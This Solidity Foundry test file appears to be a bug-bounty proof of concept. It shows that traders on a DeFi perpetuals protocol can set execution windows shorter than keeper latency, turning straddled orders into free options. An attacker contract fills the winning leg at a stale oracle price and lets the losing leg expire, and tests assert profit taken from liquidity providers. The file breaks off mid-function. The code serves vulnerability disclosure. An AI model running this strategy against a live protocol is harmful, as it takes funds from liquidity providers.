// SPDX-License-Identifier: AGPL-3.0
pragma solidity 0.8.35;

// PoC: a trader-chosen execution window shorter than keeper latency turns every pinned order into a zero-premium option.
//
// The fill price is pinned to the first Pyth update after commit (PletherOracle.sol:610-615, minPublishTime =
// commitTime + 1), execution is voluntary, and the deadline is chosen by the trader with a floor of ONE second
// (OrderLiquidationBatchLogic.sol:287-289 rejects only executionWindowSeconds == 0 || > maxExecutionWindowSeconds = 60;
// OrderLifecycleBook.sol:287-295 stores deadline = commitTimestamp + executionWindowSeconds). Past the deadline the order
// is terminal Expired before any oracle work (OrderRouterExecutionSidecar.sol:910-912, :388-394) and its whole committed
// margin is released (OrderRouter.sol:303); the open bounty returns to the owner's account when the owner's own account is
// the executor (OrderRouter.sol:336-337) or pays at most 0.20 USDG to a third-party cleaner.
// So with a window below keeper latency, no keeper can fill the order; the owner reads the move after the pinned update
// and either executes it at the stale pin (favourable) or lets it lapse for free (adverse). SECURITY.md:658-659: "binding
// order semantics and the lack of a user cancellation path prevent traders from turning queued intents into free options".
//
// Repo's own Foundry suite at a82d4fef on BasePerpTest with the DEPLOYMENT.md release parameters (asserted in setUp).
// Only USDG (MockSettlementToken) and Pyth (MockPyth) are the repo's mocks, as the program permits; every in-scope contract
// is the real one. Same Pyth model as the confirmed sibling PoCs: two feeds, 2 bps confidence, explicit FeedUpdate[] at
// commit + 1 so no executor can choose the price. Keeper latency: the real v2.0.0 executor's measured commit-to-terminal
// latency (all 269 v2.0.0 orders, deployment events; per round, the six consecutive real orders 183-188 of 6 Nov 2026).
// Order size: the largest open the protocol's own CfdEngineLens.quoteMaxOpen allows at that moment.
//
// Run (from packages/perps, file in test/poc_shortwindow/):
//   forge test --match-path 'test/poc_shortwindow/PocTest.t.sol' -vv      (add -vvvv for the raw trace)

import {BasePerpTest} from "target/perps/test/perps/BasePerpTest.sol";
import {CfdTypes} from "@plether/perps/CfdTypes.sol";
import {OrderV3Types} from "@plether/perps/OrderV3Types.sol";
import {ICfdEngineLens} from "@plether/perps/interfaces/ICfdEngineLens.sol";
import {IHousePool} from "@plether/perps/interfaces/IHousePool.sol";
import {IOrderRouterAdminHost} from "@plether/perps/interfaces/IOrderRouterAdminHost.sol";
import {IOrderRouterAccounting} from "@plether/perps/interfaces/IOrderRouterAccounting.sol";
import {MockPyth} from "@plether/test-utils/MockPyth.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {console2} from "forge-std/console2.sol";

// ======================================================================= base (release config + helpers)

abstract contract ShortWindowBase is BasePerpTest {
    uint256 internal constant PX = 1e8; // 1.00 index, 8-decimal price units
    uint64 internal constant CONF = 2e4; // 2 bps confidence on each feed (release adverse-confidence shift applies)

    address internal constant ATTACKER = address(0xA11CE);
    address internal constant KEEPER = address(0x4B33);
    address internal constant THIRD = address(0xC1EA11); // an unrelated cleaner
    address internal constant LP_J = address(0x1117);

    uint256 internal constant WEEK_MON_10UTC = 1_728_900_000;

    // Trader-chosen windows. The code floor is 1 s. Leg 1 of a straddle uses 2 s, leg 2 uses 3 s, so leg 1 is already
    // expired (prunable) when leg 2 is decided under the global FIFO.
    uint32 internal constant W1 = 2;
    uint32 internal constant W2 = 3;

    // DEPLOYMENT.md release parameters (identical to the confirmed #97858 / liquidation-cleanup PoCs).
    function _riskParams() internal pure virtual override returns (CfdTypes.RiskParams memory) {
        return CfdTypes.RiskParams({
            vpiFactor: 0.01e18,
            maxSkewRatio: 0.4e18,
            maintMarginBps: 10,
            initMarginBps: 20,
            fadMarginBps: 300,
            baseCarryBps: 500,
            minBountyAssets: 1e6,
            bountyBps: 10,
            keeperShareBps: 5000,
            protocolShareBps: 0
        });
    }

    function _initialJuniorDeposit() internal pure virtual override returns (uint256) {
        return 0;
    }

    function _initialSeniorDeposit() internal pure virtual override returns (uint256) {
        return 0;
    }

    function _initialJuniorSeedDeposit() internal pure virtual override returns (uint256) {
        return 1e6;
    }

    function _initialSeniorSeedDeposit() internal pure virtual override returns (uint256) {
        return 1e6;
    }

    function setUp() public virtual override {
        super.setUp();
        uint256 start = vm.getBlockTimestamp();
        IHousePool.PoolConfig memory poolConfig = _currentPoolConfig();
        poolConfig.maxSeniorExposureAssets = 40_000_000e6;
        poolConfig.maxSeniorShareBps = 8000;
        pool.proposePoolConfig(poolConfig);
        vm.warp(pool.poolConfigActivationTime());
        pool.finalizePoolConfig();
        IOrderRouterAdminHost.RouterConfig memory routerConfig = _routerConfig();
        routerConfig.adverseConfidenceMultiplierBps = 2500;
        routerConfig.minOpenNotionalAssets = 1000e6;
        _setRouterConfig(routerConfig);
        vm.warp(start);
        vm.roll(vm.getBlockNumber() + 1);
        _assertReleaseConfig();
    }

    // Assert the live config equals DEPLOYMENT.md (production-faithful), so the fixture cannot silently drift.
    function _assertReleaseConfig() internal view {
        (
            uint256 vpiFactor,
            uint256 maxSkewRatio,
            uint256 maintMarginBps,
            uint256 initMarginBps,
            uint256 fadMarginBps,
            uint256 baseCarryBps,
            uint256 minBountyAssets,
            uint256 bountyBps,
            uint256 keeperShareBps,
            uint256 protocolShareBps
        ) = engine.riskParams();
        assertEq(vpiFactor, 0.01e18, "vpiFactor");
        assertEq(maxSkewRatio, 0.4e18, "maxSkewRatio");
        assertEq(maintMarginBps, 10, "maintMarginBps");
        assertEq(initMarginBps, 20, "initMarginBps");
        assertEq(fadMarginBps, 300, "fadMarginBps");
        assertEq(baseCarryBps, 500, "baseCarryBps");
        assertEq(minBountyAssets, 1e6, "minBountyAssets");
        assertEq(bountyBps, 10, "bountyBps");
        assertEq(keeperShareBps, 5000, "keeperShareBps");
        assertEq(protocolShareBps, 0, "protocolShareBps");
        assertEq(engine.executionFeeBps(), 4, "executionFeeBps");
        assertEq(engine.settlementBufferBps(), 25, "settlementBufferBps");
        assertEq(router.minOpenNotionalAssets(), 1000e6, "minOpenNotionalAssets");
        assertEq(router.maxExecutionWindowSeconds(), 60, "maxExecutionWindowSeconds");
        assertEq(pool.maxSeniorExposureAssets(), 40_000_000e6, "maxSeniorExposureAssets");
        assertEq(pool.maxSeniorShareBps(), 8000, "maxSeniorShareBps");
        assertFalse(engine.isFadWindow(), "live market, not FAD");
        assertFalse(engine.isOracleFrozen(), "live market, not frozen");
    }

    function _now() internal view returns (uint256) {
        return vm.getBlockTimestamp();
    }

    function _advance(uint256 s) internal {
        vm.warp(vm.getBlockTimestamp() + s);
        vm.roll(vm.getBlockNumber() + 1);
    }

    function _warpTo(uint256 ts) internal {
        vm.warp(ts);
        vm.roll(vm.getBlockNumber() + 1);
    }

    // Explicit FeedUpdate[] -> the fill price is fixed by data, never chosen by the executor.
    function _tick(uint256 price, uint256 t) internal pure returns (bytes[] memory updateData) {
        int64 p = int64(uint64(price));
        MockPyth.FeedUpdate[] memory updates = new MockPyth.FeedUpdate[](2);
        updates[0] = MockPyth.FeedUpdate({id: BASE_PYTH_FEED_A, price: MockPyth.MockPrice(p, CONF, int32(-8), t, t - 1)});
        updates[1] = MockPyth.FeedUpdate({id: BASE_PYTH_FEED_B, price: MockPyth.MockPrice(p, CONF, int32(-8), t, t - 1)});
        updateData = new bytes[](1);
        updateData[0] = abi.encode(updates);
    }

    function _request(CfdTypes.Side side, uint256 size, uint256 margin, bool isClose, uint32 window, uint256 nonce)
        internal
        view
        returns (OrderV3Types.OrderRequest memory request)
    {
        request.clientOrderId = keccak256(abi.encode("shortwindow-straddle", nonce));
        request.side = side;
        request.sizeDelta = size;
        request.marginDelta = margin;
        request.targetPrice = (side == CfdTypes.Side.LONG) == isClose ? type(uint256).max : 1;
        request.isClose = isClose;
        request.bounds = OrderV3Types.ExecutionBounds({
            submitBy: uint64(_now()) + uint64(router.maxExecutionWindowSeconds()),
            executionWindowSeconds: window, // <= the whole lever: a trader-chosen window below keeper latency
            allowedExecutionModes: 7,
            expectedConfigHash: router.lifecycleBook().currentExecutionConfigHash(),
            maxExecutionBountyAssets: type(uint256).max,
            maxExecutionNotionalAssets: type(uint256).max,
            maxGrossAccountDebitAssets: type(uint256).max,
            maxActionChargeAssets: type(uint256).max,
            maxExplicitFeesAssets: type(uint256).max,
            maxPostPositionSize: type(uint256).max,
            minPostSettlementBalanceAssets: 0,
            minPostPositionEquityAssets: 0,
            maxPostLeverageBps: type(uint32).max
        });
    }

    function _commitTime(uint64 id) internal view returns (uint256) {
        (IOrderRouterAccounting.PendingOrderView memory v,) = router.getPendingOrderView(id);
        return uint256(v.commitTime);
    }

    function _deadline(uint64 id) internal view returns (uint256) {
        return uint256(router.lifecycleBook().pendingIntent(id).timing.executionDeadline);
    }

    function _pending(uint64 id) internal view returns (IOrderRouterAccounting.PendingOrderView memory v) {
        (v,) = router.getPendingOrderView(id);
    }

    function _isPending(uint64 id) internal view returns (bool) {
        return router.lifecycleBook().pendingIntent(id).account != address(0);
    }

    function _live(uint256 price) internal {
        bytes[] memory d = _tick(price, _now());
        vm.prank(KEEPER);
        router.updateMarkPrice(d);
    }

    function _executed(OrderV3Types.ExecutionResult memory r) internal pure returns (bool) {
        return r.terminalReason == OrderV3Types.TerminalReason.Executed;
    }

    function _sizeOf(address account) internal view returns (uint256 size) {
        (size,,,,,,) = engine.positions(account);
    }

    function _reason(uint64 id) internal view returns (OrderV3Types.TerminalReason) {
        return router.lifecycleBook().terminalOutcome(id).reason;
    }

    function _status(uint64 id) internal view returns (OrderV3Types.LifecycleStatus) {
        return router.lifecycleBook().terminalOutcome(id).status;
    }

    function _usd(uint256 atoms) internal pure returns (string memory) {
        bytes memory f = bytes(vm.toString(atoms % 1e6 + 1e6));
        bytes memory frac = new bytes(6);
        for (uint256 i; i < 6; ++i) frac[i] = f[i + 1];
        return string.concat(vm.toString(atoms / 1e6), ".", string(frac));
    }

    function _usdSigned(int256 atoms) internal pure returns (string memory) {
        return atoms < 0 ? string.concat("-", _usd(uint256(-atoms))) : string.concat("+", _usd(uint256(atoms)));
    }
}

// ======================================================================= attacker account

interface IAcctRouter {
    function commitOrder(OrderV3Types.OrderRequest calldata request) external returns (uint64 orderId);
    function executeOrder(uint64 orderId, bytes[] calldata pythUpdateData)
        external
        payable
        returns (OrderV3Types.ExecutionResult memory result);
    function expireOrder(uint64 orderId) external returns (OrderV3Types.ExecutionResult memory result);
}

interface IAcctClearinghouse {
    function depositMargin(uint256 amount) external;
    function withdrawMargin(uint256 amount) external;
    function balanceAssets(address account) external view returns (uint256);
}

/// @notice An ordinary contract trading account. Its ONLY levers: the trader-chosen short execution window on its own
///         orders, and executing them (favourable) or not (adverse). It never touches pool depth, never settles LP
///         epochs, never liquidates anything, never adds margin.
contract OptionAccount {
    address internal immutable owner;
    IAcctRouter internal immutable router;
    IAcctClearinghouse internal immutable clearinghouse;
    IERC20 internal immutable usdg;

    constructor(address router_, address clearinghouse_, address usdg_) {
        owner = msg.sender;
        router = IAcctRouter(router_);
        clearinghouse = IAcctClearinghouse(clearinghouse_);
        usdg = IERC20(usdg_);
    }

    modifier onlyOwner() {
        require(msg.sender == owner, "owner");
        _;
    }

    function fund(uint256 amount) external onlyOwner {
        usdg.transferFrom(owner, address(this), amount);
        usdg.approve(address(clearinghouse), amount);
        clearinghouse.depositMargin(amount);
    }

    function commit(OrderV3Types.OrderRequest calldata request) external onlyOwner returns (uint64 orderId) {
        orderId = router.commitOrder(request);
    }

    /// @dev Exercise: execute the own order with its pinned update. Also prunes an earlier, already-lapsed FIFO head.
    function execute(uint64 id, bytes[] calldata pinned) external onlyOwner returns (OrderV3Types.ExecutionResult memory r) {
        r = router.executeOrder(id, pinned);
    }

    function expire(uint64 id) external onlyOwner returns (OrderV3Types.ExecutionResult memory r) {
        r = router.expireOrder(id);
    }

    function withdrawAll() external onlyOwner {
        uint256 bal = clearinghouse.balanceAssets(address(this));
        if (bal != 0) clearinghouse.withdrawMargin(bal);
        uint256 w = usdg.balanceOf(address(this));
        if (w != 0) usdg.transfer(owner, w);
    }
}

// ======================================================================= the PoC

contract PocTest is ShortWindowBase {
    uint256 internal constant DEPTH = 10_000_000e6; // victim LP_J Junior (as in the confirmed sibling PoCs)
    uint256 internal constant MARGIN = 200_000e6; // per leg
    uint256 internal constant FUND = 400_000e6; // per account (two accounts: 800,000 USDG attacker capital)

    // Release-move path and size of the confirmed Critical #97858 PoC: six rounds of 30 bps, up/down/up/down/down/up.
    uint256 internal constant ROUNDS = 6;
    uint256 internal constant MOVE_BP = 30;

    // Real v2.0.0 executor latency (commit block to terminal block, seconds) of the six consecutive real orders
    // 183..188 committed on Fri 6 Nov 2026 12:51-13:53 UTC (provenance/keeper-latency-v2.0.0-summary.txt):
    // 4, 6, 7, 4, 5, 6. All-269-order distribution: median 5 s, p25 3 s, min 1 s.
    function _keeperLatency(uint256 k) internal pure returns (uint256) {
        uint8[6] memory l = [4, 6, 7, 4, 5, 6];
        return l[k % 6];
    }

    // Real 6-Nov NFP basket move, pinned 13:30:00 update -> next real update 13:30:35 (deployment's own marks):
    // 96,318,319 -> 96,192,674 (-13.04 bp); the release was readable on public trades by +1.3 s (-5.4 bp).
    uint256 internal constant NFP_PIN_MARK = 96_318_319;
    uint256 internal constant NFP_NEXT_MARK = 96_192_674;

    enum Mode {
        Attack,
        Honest,
        Baseline
    }

    struct Leg {
        OptionAccount acct;
        CfdTypes.Side side;
        uint64 id;
        uint32 window;
    }

    struct Outcome {
        uint256 attackerWallet;
        uint256 victimValue;
        uint256 poolAssets;
        int256[ROUNDS] roundPnl;
        uint256[ROUNDS] notional;
        uint256 lapses; // Expired free cancels
        uint256 fills; // stale-pin fills
    }

    OptionAccount internal acctL;
    OptionAccount internal acctS;
    uint256 internal nonce;

    function _commit(OptionAccount acct, CfdTypes.Side side, uint256 size, uint256 margin, bool isClose, uint32 window)
        internal
        returns (uint64 id)
    {
        OrderV3Types.OrderRequest memory req = _request(side, size, margin, isClose, window, ++nonce);
        vm.prank(ATTACKER);
        id = acct.commit(req);
    }

    function _keeperExec(uint64 id, uint256 price) internal returns (OrderV3Types.ExecutionResult memory r) {
        bytes[] memory d = _tick(price, _commitTime(id) + 1);
        vm.prank(KEEPER);
        r = router.executeOrder(id, d);
    }

    function _ownerExec(OptionAccount acct, uint64 id, uint256 price) internal returns (OrderV3Types.ExecutionResult memory r) {
        bytes[] memory d = _tick(price, _commitTime(id) + 1);
        vm.prank(ATTACKER);
        r = acct.execute(id, d);
    }

    /// @dev The largest open the protocol's own lens allows, quoted 10 bp above the price so the skew cap still holds at
    ///      the confidence-shifted execution price.
    function _maxSize(OptionAccount acct, CfdTypes.Side side) internal view returns (uint256 size) {
        ICfdEngineLens.MaxOpenQuote memory q = engineLens.quoteMaxOpen(address(acct), side, MARGIN, (PX * 10_010) / 10_000);
        size = (q.maxSizeDelta / CfdTypes.SIZE_QUANTUM) * CfdTypes.SIZE_QUANTUM;
        if (size == 0) {
            console2.log("lens zero capacity: limitingReason / side / free", uint256(q.limitingReason), uint256(side), clearinghouse.balanceAssets(address(acct)));
        }
        require(size != 0, "lens: no capacity");
    }

    // ---- setup

    function _newAccount() internal returns (OptionAccount acct) {
        settlementToken.mint(ATTACKER, FUND);
        vm.prank(ATTACKER);
        acct = new OptionAccount(address(router), address(clearinghouse), address(settlementToken));
        vm.prank(ATTACKER);
        settlementToken.approve(address(acct), FUND);
        vm.prank(ATTACKER);
        acct.fund(FUND);
    }

    function _setup() internal {
        _warpTo(WEEK_MON_10UTC);
        _fundJunior(LP_J, DEPTH);
        _advance(5);
        _live(PX);
        acctL = _newAccount();
        acctS = _newAccount();
    }

    function _accountBalances() internal view returns (uint256) {
        return clearinghouse.balanceAssets(address(acctL)) + clearinghouse.balanceAssets(address(acctS));
    }

    // ---- one straddle round. `down` = the basket price falls after the pinned update (LONG wins, SHORT loses).

    function _round(uint256 k, Mode mode, bool down, uint256 moveBp, uint256 latency)
        internal
        returns (int256 pnl, uint256 notional)
    {
        _advance(1 hours); // one release per round, as in the confirmed sibling PoCs
        _live(PX);
        if (mode == Mode.Baseline) return (0, 0);
        uint256 p1 = down ? PX - (PX * moveBp) / 10_000 : PX + (PX * moveBp) / 10_000;
        uint256 w0 = _accountBalances();

        // Both legs at the largest size the lens allows, committed in the same block. Order alternates per round.
        uint256 sizeL = _maxSize(acctL, CfdTypes.Side.LONG);
        uint256 sizeS = _maxSize(acctS, CfdTypes.Side.SHORT);
        notional = (sizeL * PX) / 1e20;
        bool longFirst = k % 2 == 1;
        uint32 wa = mode == Mode.Honest ? 60 : W1;
        uint32 wb = mode == Mode.Honest ? 60 : W2;
        Leg[2] memory legs;
        legs[0] = longFirst ? Leg(acctL, CfdTypes.Side.LONG, 0, wa) : Leg(acctS, CfdTypes.Side.SHORT, 0, wa);
        legs[1] = longFirst ? Leg(acctS, CfdTypes.Side.SHORT, 0, wb) : Leg(acctL, CfdTypes.Side.LONG, 0, wb);
        legs[0].id = _commit(legs[0].acct, legs[0].side, legs[0].side == CfdTypes.Side.LONG ? sizeL : sizeS, MARGIN, false, legs[0].window);
        legs[1].id = _commit(legs[1].acct, legs[1].side, legs[1].side == CfdTypes.Side.LONG ? sizeL : sizeS, MARGIN, false, legs[1].window);
        uint256 c = _now();
        assertEq(_deadline(legs[0].id), c + legs[0].window, "deadline = commit + window (leg 1)");
        assertEq(_deadline(legs[1].id), c + legs[1].window, "deadline = commit + window (leg 2)");

        // commit + 1: the pinned update prints at PX. The move lands after it and is readable by commit + 2.
        _advance(1);

        if (mode == Mode.Attack) {
            // Each leg, at its own deadline second, is executed by its owner only if the move favours its side.
            for (uint256 i; i < 2; ++i) {
                _warpTo(c + legs[i].window);
                bool favourable = (legs[i].side == CfdTypes.Side.LONG) == down;
                if (favourable) {
                    require(_executed(_ownerExec(legs[i].acct, legs[i].id, PX)), "favourable leg fills at the stale pin");
                }
            }
        }

        // The real executor reaches every still-pending order at its measured latency for this round.
        _warpTo(c + latency);
        for (uint256 i; i < 2; ++i) {
            if (_isPending(legs[i].id)) _keeperExec(legs[i].id, PX);
        }
        for (uint256 i; i < 2; ++i) {
            OrderV3Types.TerminalReason r = _reason(legs[i].id);
            if (mode == Mode.Attack) {
                bool favourable = (legs[i].side == CfdTypes.Side.LONG) == down;
                if (favourable) {
                    assertEq(uint256(r), uint256(OrderV3Types.TerminalReason.Executed), "winner filled at the stale pin");
                } else {
                    assertEq(uint256(r), uint256(OrderV3Types.TerminalReason.Expired), "loser lapsed: Expired, never filled");
                    assertEq(_sizeOf(address(legs[i].acct)), 0, "loser holds no position");
                }
            } else {
                assertEq(uint256(r), uint256(OrderV3Types.TerminalReason.Executed), "honest: executor fills at the pin");
            }
        }

        // Close every filled leg at the moved price: a fresh update prints at p1, close pinned at its commit + 1,
        // executed by the real executor at this round's latency.
        _advance(30);
        _live(p1);
        uint64[2] memory closes;
        for (uint256 i; i < 2; ++i) {
            uint256 sz = _sizeOf(address(legs[i].acct));
            if (sz != 0) closes[i] = _commit(legs[i].acct, legs[i].side, sz, 0, true, 60);
        }
        _advance(latency);
        for (uint256 i; i < 2; ++i) {
            if (closes[i] != 0) require(_executed(_keeperExec(closes[i], p1)), "close fills at the moved price");
        }
        assertEq(_sizeOf(address(acctL)) + _sizeOf(address(acctS)), 0, "flat after the round");
        pnl = int256(_accountBalances()) - int256(w0);
    }

    // ---- one world

    function _run(Mode mode, uint256 rounds, uint256 moveBp, bool nfp) internal returns (Outcome memory o) {
        for (uint256 k; k < rounds; ++k) {
            bool down = nfp ? true : (k == 1 || k == 3 || k == 4); // up, down, up, down, down, up
            uint256 latency = nfp ? 6 : _keeperLatency(k);
            (o.roundPnl[k], o.notional[k]) = _round(k, mode, down, moveBp, latency);
            if (mode == Mode.Attack) {
                ++o.fills;
                ++o.lapses;
            }
        }
        vm.startPrank(ATTACKER);
        acctL.withdrawAll();
        acctS.withdrawAll();
        vm.stopPrank();
        // end state, read from the deployed contracts (visible as call returns in the -vvvv trace)
        o.attackerWallet = settlementToken.balanceOf(ATTACKER);
        o.victimValue = juniorVault.convertToAssets(juniorVault.balanceOf(LP_J));
        o.poolAssets = pool.totalAssets();
    }

    function _report(string memory title, Outcome memory a, Outcome memory h, Outcome memory b, uint256 rounds) internal pure {
        int256 attackerNet = int256(a.attackerWallet) - int256(2 * FUND);
        int256 honestNet = int256(h.attackerWallet) - int256(2 * FUND);
        console2.log(title);
        console2.log(string.concat("  ATTACKER wallet  start ", _usd(2 * FUND), "  end ", _usd(a.attackerWallet), "  delta ", _usdSigned(attackerNet)));
        console2.log(string.concat("  VICTIM LP_J Junior  baseline ", _usd(b.victimValue), "  attack ", _usd(a.victimValue), "  delta ", _usdSigned(int256(a.victimValue) - int256(b.victimValue))));
        console2.log(string.concat("  HousePool.totalAssets  baseline ", _usd(b.poolAssets), "  attack ", _usd(a.poolAssets), "  delta ", _usdSigned(int256(a.poolAssets) - int256(b.poolAssets))));
        console2.log(string.concat("  same orders without the option (honest, executor fills both legs): attacker ", _usdSigned(honestNet), ", LP_J vs honest ", _usdSigned(int256(a.victimValue) - int256(h.victimValue))));
        for (uint256 k; k < rounds; ++k) {
            console2.log(string.concat("  round ", vm.toString(k + 1), ": leg notional ", _usd(a.notional[k]), " USDG, attack P&L ", _usdSigned(a.roundPnl[k]), ", honest P&L ", _usdSigned(h.roundPnl[k])));
        }
    }

    // =================================================================== tests

    function _committed(address a) internal view returns (uint256) {
        return clearinghouse.getLockedMarginBuckets(a).committedOrderMarginAssets;
    }

    function _free(address a) internal view returns (uint256) {
        return clearinghouse.getPnlIsolationBuckets(a).freeSettlementAssets;
    }

    /// @notice ROOT: a 2 s / 3 s window is a legal request, the stored deadline is exactly commit + W, and a lapsed order
    ///         is cancelled for free: the whole committed margin and the open bounty return to the owner.
    function test_execution_window_below_keeper_latency_root_shortWindowIsAcceptedAndLapsesToFreeCancel() public {
        _setup();
        _advance(30);
        _live(PX);
        uint256 size = _maxSize(acctL, CfdTypes.Side.LONG);
        uint256 totalBefore = clearinghouse.balanceAssets(address(acctL));
        uint256 freeBefore = _free(address(acctL));
        assertEq(_committed(address(acctL)), 0, "no committed-order margin before the open");

        uint64 t1 = _commit(acctL, CfdTypes.Side.LONG, size, MARGIN, false, W2);
        uint256 openBounty = _pending(t1).executionBountyAssets;
        assertEq(_deadline(t1), _commitTime(t1) + W2, "deadline = commitTimestamp + executionWindowSeconds");
        assertEq(_committed(address(acctL)), MARGIN, "committed-order margin bucket holds the margin");
        assertEq(_free(address(acctL)), freeBefore - MARGIN - openBounty, "free settlement dropped by margin + bounty");

        _advance(uint256(W2) + 1); // past the deadline
        vm.prank(ATTACKER);
        acctL.expire(t1);
        assertEq(uint256(_reason(t1)), uint256(OrderV3Types.TerminalReason.Expired), "t1 lapsed as Expired");
        assertEq(_committed(address(acctL)), 0, "committed margin fully released on lapse");
        assertEq(_free(address(acctL)), freeBefore, "free settlement fully restored");
        assertEq(clearinghouse.balanceAssets(address(acctL)), totalBefore, "total balance unchanged (cost 0)");
        assertEq(_sizeOf(address(acctL)), 0, "no position");
        console2.log(string.concat("root: ", _usd((size * PX) / 1e20), " USDG LONG, window ", vm.toString(uint256(W2)), " s, margin ", _usd(MARGIN), ", bounty ", _usd(openBounty), "; lapse cost to owner 0"));
    }

    /// @notice PATH: the lapse is terminal Expired (2) / Failed (3) with no liquidation, no settleLpEpoch and no pool-depth
    ///         change. Owner-expiry costs 0; a third-party cleaner costs the owner only the open bounty (<= 0.20 USDG).
    function test_execution_window_below_keeper_latency_path_expiryIsTerminalExpired_costAtMostBounty() public {
        _setup();
        _advance(30);
        _live(PX);
        uint256 size = _maxSize(acctL, CfdTypes.Side.LONG);
        uint256 balA0 = clearinghouse.balanceAssets(address(acctL));
        uint64 t1 = _commit(acctL, CfdTypes.Side.LONG, size, MARGIN, false, W2);
        _advance(uint256(W2) + 1);
        uint256 depthBefore = pool.totalAssets();
        vm.prank(ATTACKER);
        acctL.expire(t1);
        OrderV3Types.TerminalOutcome memory oc = router.lifecycleBook().terminalOutcome(t1);
        assertEq(uint256(oc.status), uint256(OrderV3Types.LifecycleStatus.Failed), "t1 failed");
        assertEq(uint256(oc.reason), uint256(OrderV3Types.TerminalReason.Expired), "t1 lapsed as Expired");
        assertEq(pool.totalAssets(), depthBefore, "LP depth unchanged by the lapse");
        assertEq(clearinghouse.balanceAssets(address(acctL)), balA0, "owner-expiry: margin and bounty back, cost 0");

        _advance(30);
        _live(PX);
        uint256 balB0 = clearinghouse.balanceAssets(address(acctL));
        uint64 t2 = _commit(acctL, CfdTypes.Side.LONG, size, MARGIN, false, W2);
        _advance(uint256(W2) + 1);
        vm.prank(THIRD);
        router.expireOrder(t2);
        assertEq(uint256(_reason(t2)), uint256(OrderV3Types.TerminalReason.Expired), "t2 lapsed as Expired");
        assertLe(balB0 - clearinghouse.balanceAssets(address(acctL)), 200_000, "third-party cleaner: cost <= 0.20 USDG");
        assertEq(_sizeOf(address(acctL)), 0, "no position");
    }

    /// @notice LATENCY: the real executor's measured latencies against the windows. 2 s order reached at 3 s (the
    ///         fastest 6-Nov latency) and 3 s order reached at 4 s (the fastest of orders 183-188) are Expired; the
    ///         boundary is shown too: a 3 s order reached at 3 s fills at the pin.
    function test_execution_window_below_keeper_latency_latency_realExecutorCannotFillShortWindow() public {
        _setup();
        uint256[3] memory win = [uint256(W1), uint256(W2), uint256(W2)];
        uint256[3] memory lat = [uint256(3), uint256(4), uint256(3)];
        for (uint256 i; i < 3; ++i) {
            _advance(1 hours);
            _live(PX);
            uint256 size = _maxSize(acctS, CfdTypes.Side.SHORT);
            uint64 id = _commit(acctS, CfdTypes.Side.SHORT, size, MARGIN, false, uint32(win[i]));
            uint256 c = _now();
            _warpTo(c + lat[i]);
            OrderV3Types.ExecutionResult memory r = _keeperExec(id, PX);
            console2.log(string.concat("  window ", vm.toString(win[i]), " s, executor at commit + ", vm.toString(lat[i]), " s: terminal reason ", vm.toString(uint256(r.terminalReason)), " (1 Executed, 2 Expired)"));
            if (lat[i] > win[i]) {
                assertEq(uint256(r.terminalReason), uint256(OrderV3Types.TerminalReason.Expired), "executor too late: Expired");
                assertEq(_sizeOf(address(acctS)), 0, "never filled at the pin");
            } else {
                assertEq(uint256(r.terminalReason), uint256(OrderV3Types.TerminalReason.Executed), "boundary: fills");
                _advance(1);
                _live(PX);
                uint64 cl = _commit(acctS, CfdTypes.Side.SHORT, _sizeOf(address(acctS)), 0, true, 60);
                _advance(1);
                require(_executed(_keeperExec(cl, PX)), "close");
            }
        }
    }

    /// @notice IMPACT (release moves): six rounds of 30 bps, the path and size of the confirmed #97858 PoC. Every round
    ///         the attacker commits a LONG and a SHORT at the lens maximum; the winner fills at the stale pin, the loser
    ///         lapses. Three worlds from one snapshot; every figure read from system state.
    function test_execution_window_below_keeper_latency_impact_maxStraddle_releaseMoves() public {
        _setup();
        uint256 snap = vm.snapshotState();
        Outcome memory a = _run(Mode.Attack, ROUNDS, MOVE_BP, false);
        vm.revertToState(snap);
        snap = vm.snapshotState();
        Outcome memory h = _run(Mode.Honest, ROUNDS, MOVE_BP, false);
        vm.revertToState(snap);
        Outcome memory b = _run(Mode.Baseline, ROUNDS, MOVE_BP, false);

        console2.log("IMPACT row: Direct theft of any user funds, whether at-rest or in-motion, other than unclaimed yield (Critical)");
        _report("=== six 30 bp release rounds, executor at its real latencies (4,6,7,4,5,6 s)", a, h, b, ROUNDS);

        assertEq(a.fills, ROUNDS, "every round: the winner fills at the stale pin");
        assertEq(a.lapses, ROUNDS, "every round: the loser lapses Expired");
        assertApproxEqAbs(b.attackerWallet, 2 * FUND, 10, "baseline: capital unchanged");
        assertGt(a.attackerWallet, 2 * FUND, "ATTACK: attacker wallet ends above its capital");
        assertLt(h.attackerWallet, 2 * FUND, "HONEST: the same binding orders lose");
        assertLt(a.victimValue, b.victimValue, "victim LP_J below the no-attacker baseline");
        for (uint256 k; k < ROUNDS; ++k) assertGt(a.roundPnl[k], 0, "every round profitable, either direction");
    }

    /// @notice IMPACT (real 6-Nov NFP magnitude): one round with the deployment's own NFP move (pinned 13:30:00 mark to
    ///         the next real mark, -13.04 bp) and the executor's 6-Nov median latency (6 s).
    function test_execution_window_below_keeper_latency_impact_maxStraddle_realNfpMove() public {
        _setup();
        uint256 p1 = (PX * NFP_NEXT_MARK) / NFP_PIN_MARK; // the real ratio applied to the 1.00 fixture basket
        uint256 snap = vm.snapshotState();
        Outcome memory a = _runNfp(Mode.Attack, p1);
        vm.revertToState(snap);
        snap = vm.snapshotState();
        Outcome memory h = _runNfp(Mode.Honest, p1);
        vm.revertToState(snap);
        Outcome memory b = _runNfp(Mode.Baseline, p1);

        console2.log("IMPACT row: Direct theft of any user funds, whether at-rest or in-motion, other than unclaimed yield (Critical)");
        _report("=== one round at the real 6-Nov NFP move (-13.04 bp), executor at its 6-Nov median (6 s)", a, h, b, 1);
        assertGt(a.attackerWallet, 2 * FUND, "ATTACK: attacker wallet ends above its capital");
        assertLt(h.attackerWallet, 2 * FUND, "HONEST: the same binding orders lose");
        assertLt(a.victimValue, b.victimValue, "victim LP_J below the no-attacker baseline");
    }

    // The NFP round uses the exact real ratio instead of a whole-bp move.
    function _runNfp(Mode mode, uint256 p1) internal returns (Outcome memory o) {
        (o.roundPnl[0], o.notional[0]) = _roundWithPrice(mode, p1, 6);
        vm.startPrank(ATTACKER);
        acctL.withdrawAll();
        acctS.withdrawAll();
        vm.stopPrank();
        o.attackerWallet = settlementToken.balanceOf(ATTACKER);
        o.victimValue = juniorVault.convertToAssets(juniorVault.balanceOf(LP_J));
        o.poolAssets = pool.totalAssets();
    }

    function _roundWithPrice(Mode mode, uint256 p1, uint256 latency) internal returns (int256 pnl, uint256 notional) {
        // identical to _round with down = true, an exact close price, SHORT leg first
        _advance(1 hours);
        _live(PX);
        if (mode == Mode.Baseline) return (0, 0);
